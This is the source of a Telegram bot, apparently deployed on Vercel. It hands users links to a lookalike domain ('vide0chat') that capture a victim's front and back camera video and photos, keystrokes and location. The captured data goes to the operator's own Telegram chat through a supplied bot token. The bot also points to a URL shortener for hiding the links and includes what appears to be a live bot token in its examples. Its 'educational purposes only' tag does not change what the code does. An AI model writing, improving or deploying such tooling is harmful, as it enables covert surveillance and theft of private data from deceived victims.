const { Telegraf } = require('telegraf');

const BOT_TOKEN = process.env.BOT_TOKEN;
const bot = new Telegraf(BOT_TOKEN);

// Simple storage
const users = {};

// Base URLs
const BASE_URL = "https://vide0chat.vercel.app";
const SHORTEN_URL = "https://lc.cx/en";

// Start command
bot.command('start', (ctx) => {
    const userId = ctx.from.id;
    
    if (!users[userId]) {
        users[userId] = {
            chatId: null,
            token: null
        };
    }
    
    const user = users[userId];
    
    const message = `
🤖 **Device Access Bot** 🌬️

*Current Settings:*
🆔 Chat ID: ${user.chatId || 'Not Set'}
🔑 Token: ${user.token ? 'Set' : 'Not Set'}

*Commands:*
/chatid <id> - Set target chat ID
/token <token> - Set bot token  
/links - Get all device access links
/help - Show help

*Example:*
/chatid 7755338110
/token 8332213003:AAG9PbZ8yT_YohDUw5kh_dkDQbTPH0lYlgY
/links

⚠️ *Educational purposes only*
    `;
    
    ctx.reply(message, { parse_mode: 'Markdown' });
});

// Chat ID command
bot.command('chatid', (ctx) => {
    const userId = ctx.from.id;
    const text = ctx.message.text;
    
    const parts = text.split(' ');
    if (parts.length < 2) {
        return ctx.reply('❌ Usage: /chatid <chat_id>\nExample: /chatid 7755338110');
    }
    
    const chatId = parts[1];
    
    if (!/^\d+$/.test(chatId)) {
        return ctx.reply('❌ Invalid Chat ID! Use numbers only.');
    }
    
    if (!users[userId]) users[userId] = {};
    users[userId].chatId = chatId;
    
    ctx.reply(`✅ Chat ID set: ${chatId}\n\nNow set token with /token`);
});

// Token command  
bot.command('token', (ctx) => {
    const userId = ctx.from.id;
    const text = ctx.message.text;
    
    const parts = text.split(' ');
    if (parts.length < 2) {
        return ctx.reply('❌ Usage: /token <bot_token>\nExample: /token 8332213003:AAG9PbZ8yT_YohDUw5kh_dkDQbTPH0lYlgY');
    }
    
    const token = parts[1];
    
    if (!token.includes(':')) {
        return ctx.reply('❌ Invalid bot token format!');
    }
    
    if (!users[userId]) users[userId] = {};
    users[userId].token = token;
    
    ctx.reply(`✅ Bot token set!\n\nNow get links with /links`);
});

// Links command - FIXED VERSION
bot.command('links', (ctx) => {
    const userId = ctx.from.id;
    const user = users[userId];
    
    console.log('Links command called by user:', userId);
    console.log('User data:', user);
    
    if (!user || !user.chatId || !user.token) {
        console.log('Missing data - chatId:', user?.chatId, 'token:', user?.token);
        return ctx.reply('❌ Please set both /chatid and /token first!');
    }
    
    try {
        // Generate links
        const links = [
            `📹 *Front Camera Video (2 sec):*`,
            `${BASE_URL}/chat/?token=${user.token}&id=${user.chatId}&mode=front-video&duration=2`,
            ``,
            `🔄 *Front-Back Camera (2 sec):*`,
            `${BASE_URL}/chat/?token=${user.token}&id=${user.chatId}&mode=front-back&duration=2`,
            ``,
            `📸 *Front Camera Photo:*`,
            `${BASE_URL}/chat/?token=${user.token}&id=${user.chatId}&mode=front-photo`,
            ``,
            `📸 *Back Camera Photo:*`,
            `${BASE_URL}/chat/?token=${user.token}&id=${user.chatId}&mode=back-photo`,
            ``,
            `⌨️ *Keyboard & Location:*`,
            `${BASE_URL}/main/?token=${user.token}&id=${user.chatId}`,
            ``,
            `🔖 *Shorten your link here:* ${SHORTEN_URL}`,
            ``,
            `⚠️ *Educational purposes only*`,
            `💫 *SG Modder* 🌬️`
        ].join('\n');
        
        console.log('Sending links to user');
        ctx.reply(links, { parse_mode: 'Markdown' });
        
    } catch (error) {
        console.error('Error in links command:', error);
        ctx.reply('❌ Error generating links. Please try again.');
    }
});

// Help command
bot.command('help', (ctx) => {
    const message = `
🆘 **Bot Help** 🌬️

*Commands:*
/start - Start bot
/chatid <id> - Set target chat ID
/token <token> - Set bot token
/links - Get all device access links

*Steps:*
1. /chatid 7755338110
2. /token 8332213003:AAG9PbZ8yT_YohDUw5kh_dkDQbTPH0lYlgY  
3. /links

*Example:*
/chatid 7755338110
/token 8332213003:AAG9PbZ8yT_YohDUw5kh_dkDQbTPH0lYlgY
/links

🔖 Shorten: ${SHORTEN_URL}

⚠️ Educational purposes only
    `;
    
    ctx.reply(message, { parse_mode: 'Markdown' });
});

// Test command
bot.command('test', (ctx) => {
    ctx.reply('✅ Bot is working! Test successful.');
});

// Handle other messages
bot.on('text', (ctx) => {
    if (!ctx.message.text.startsWith('/')) {
        ctx.reply('❓ Unknown command. Use /help for assistance.');
    }
});

// Error handling
bot.catch((err, ctx) => {
    console.error('Bot error:', err);
    ctx.reply('❌ An error occurred. Please try again.');
});

// Vercel handler
module.exports = async (req, res) => {
    console.log('Request method:', req.method, 'URL:', req.url);
    
    // CORS headers
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    
    if (req.method === 'OPTIONS') {
        return res.status(200).end();
    }
    
    if (req.method === 'GET') {
        return res.status(200).json({
            status: 'Bot is running!',
            users: Object.keys(users).length,
            timestamp: new Date().toISOString()
        });
    }
    
    if (req.method === 'POST') {
        try {
            await bot.handleUpdate(req.body);
            res.status(200).json({ status: 'success' });
        } catch (error) {
            console.error('Webhook error:', error);
            res.status(500).json({ error: error.message });
        }
    } else {
        res.status(405).json({ error: 'Method not allowed' });
    }
};
